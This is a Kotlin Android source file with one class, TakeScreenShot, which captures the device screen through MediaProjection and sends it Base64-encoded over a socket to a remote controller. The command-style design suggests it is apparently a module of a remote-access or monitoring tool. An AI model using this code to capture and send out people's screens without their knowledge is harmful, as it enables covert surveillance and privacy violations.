package mr.suraj.tasks

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.Image
import android.media.ImageReader
import android.media.projection.MediaProjectionManager
import android.os.Handler
import android.os.SystemClock
import android.util.Base64
import android.util.DisplayMetrics
import android.util.Log
import android.view.WindowManager
import mr.suraj.utils.Constants
import org.json.JSONObject
import java.io.ByteArrayOutputStream

class TakeScreenShot(
    private val ctx: Context,
    private val handler: Handler,
    private val resultCode: Int,
    private val data: Intent?
) : Thread() {

    private fun takeScreenShot() {
        try {
            SystemClock.sleep(1000)

            if (data == null) {
                sendError("MediaProjection data is null")
                return
            }

            val metrics = DisplayMetrics()
            val windowManager = ctx.getSystemService(Context.WINDOW_SERVICE) as? WindowManager
            if (windowManager == null) {
                sendError("WindowManager not available")
                return
            }

            val mgr = ctx.getSystemService(Activity.MEDIA_PROJECTION_SERVICE) as? MediaProjectionManager
            if (mgr == null) {
                sendError("MediaProjectionManager not available")
                return
            }

            windowManager.defaultDisplay.getMetrics(metrics)

            // Reduce resolution for memory efficiency (50% of original)
            val width = (metrics.widthPixels * 0.5).toInt()
            val height = (metrics.heightPixels * 0.5).toInt()

            val mMediaProjection = mgr.getMediaProjection(resultCode, data)
            val imgReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)

            var flagScreenShot = true

            val onImageAvailableListener = ImageReader.OnImageAvailableListener { reader ->
                if (!flagScreenShot) return@OnImageAvailableListener

                var image: Image? = null
                var bitmap: Bitmap? = null

                try {
                    image = reader?.acquireLatestImage()

                    if (image != null) {
                        flagScreenShot = false

                        val planes = image.planes
                        val buffer = planes[0].buffer
                        val pixelStride = planes[0].pixelStride
                        val rowStride = planes[0].rowStride
                        val rowPadding = rowStride - pixelStride * image.width

                        bitmap = Bitmap.createBitmap(
                            image.width + rowPadding / pixelStride,
                            image.height,
                            Bitmap.Config.RGB_565  // Lower memory usage
                        )
                        bitmap.copyPixelsFromBuffer(buffer)

                        // Compress and send
                        val base64 = encodeImage(bitmap)

                        val obj = JSONObject().apply {
                            put("name", System.currentTimeMillis())
                            put("image64", base64)
                            put("dataType", "downloadImage")
                        }

                        Constants.socket?.emit("usrData", obj)
                        Log.d(Constants.tag, "Screenshot captured successfully")

                    }
                } catch (e: Exception) {
                    Log.e(Constants.tag, "Error processing screenshot: ${e.message}")
                    sendError("Error processing screenshot: ${e.message}")
                } finally {
                    image?.close()
                    bitmap?.recycle()
                    imgReader.setOnImageAvailableListener(null, null)
                    mMediaProjection.stop()
                }
            }

            mMediaProjection.createVirtualDisplay(
                "ScreenCapture",
                width,
                height,
                metrics.densityDpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imgReader.surface,
                null,
                handler
            )

            imgReader.setOnImageAvailableListener(onImageAvailableListener, handler)

            // Timeout after 5 seconds
            handler.postDelayed({
                if (flagScreenShot) {
                    mMediaProjection.stop()
                    imgReader.close()
                    sendError("Screenshot timeout")
                }
            }, 5000)

        } catch (e: Exception) {
            Log.e(Constants.tag, "Screenshot error: ${e.message}")
            sendError("Screenshot failed: ${e.message}")
        }
    }

    private fun encodeImage(bm: Bitmap): String {
        val baos = ByteArrayOutputStream()
        // Reduce quality to 70% for faster transfer
        bm.compress(Bitmap.CompressFormat.JPEG, 70, baos)
        val b = baos.toByteArray()
        return Base64.encodeToString(b, Base64.NO_WRAP)
    }

    private fun sendError(message: String) {
        try {
            val obj = JSONObject().apply {
                put("error", message)
                put("dataType", "error")
                put("command", "takeScreenShot")
            }
            Constants.socket?.emit("usrData", obj)
        } catch (e: Exception) {
            Log.e(Constants.tag, "Failed to send error: ${e.message}")
        }
    }

    override fun run() {
        super.run()
        takeScreenShot()
    }
}